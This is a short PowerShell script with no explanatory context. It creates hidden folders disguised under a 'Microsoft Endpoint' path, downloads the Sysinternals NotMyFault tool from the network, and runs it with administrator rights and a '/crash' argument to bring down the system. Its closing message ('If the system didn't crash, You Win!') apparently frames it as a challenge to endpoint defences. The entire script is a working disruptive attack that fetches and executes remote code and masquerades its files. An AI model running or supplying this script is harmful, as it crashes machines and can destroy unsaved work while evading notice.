$baseDir = "C:\Microsoft Endpoint\MSEPS\UTLS\TRLSS\OPLIRS"
mkdir $baseDir -ErrorAction SilentlyContinue
  
(Get-Item "C:\Microsoft Endpoint").Attributes = (Get-Item "C:\Microsoft Endpoint").Attributes -bor [System.IO.FileAttributes]::Hidden
(Get-Item "C:\Microsoft Endpoint\MSEPS").Attributes = (Get-Item "C:\Microsoft Endpoint").Attributes -bor [System.IO.FileAttributes]::Hidden
(Get-Item "C:\Microsoft Endpoint\MSEPS\UTLS").Attributes = (Get-Item "C:\Microsoft Endpoint").Attributes -bor [System.IO.FileAttributes]::Hidden
(Get-Item "C:\Microsoft Endpoint\MSEPS\UTLS\TRLSS").Attributes = (Get-Item "C:\Microsoft Endpoint").Attributes -bor [System.IO.FileAttributes]::Hidden
(Get-Item "C:\Microsoft Endpoint\MSEPS\UTLS\TRLSS\OPLIRS").Attributes = (Get-Item "C:\Microsoft Endpoint").Attributes -bor [System.IO.FileAttributes]::Hidden 

$targetFile = "notmyfaultc64.exe"
$progName = [System.IO.Path]::GetFileNameWithoutExtension($targetFile)

$progDir = Join-Path $baseDir $progName
mkdir $progDir -ErrorAction SilentlyContinue

$downloadUrl = "https://live.sysinternals.com/$targetFile" 
$destination = Join-Path $progDir $targetFile 

Invoke-WebRequest -Uri $downloadUrl -OutFile $destination 

Set-Location $progDir

Start-Process -FilePath $destination 

$arguments = "/crash 0x05"

Start-Process -FilePath $destination -ArgumentList $arguments -Verb RunAs -Wait 

Write-Host "Start-Process returned. If the system didn't crash, You Win!"

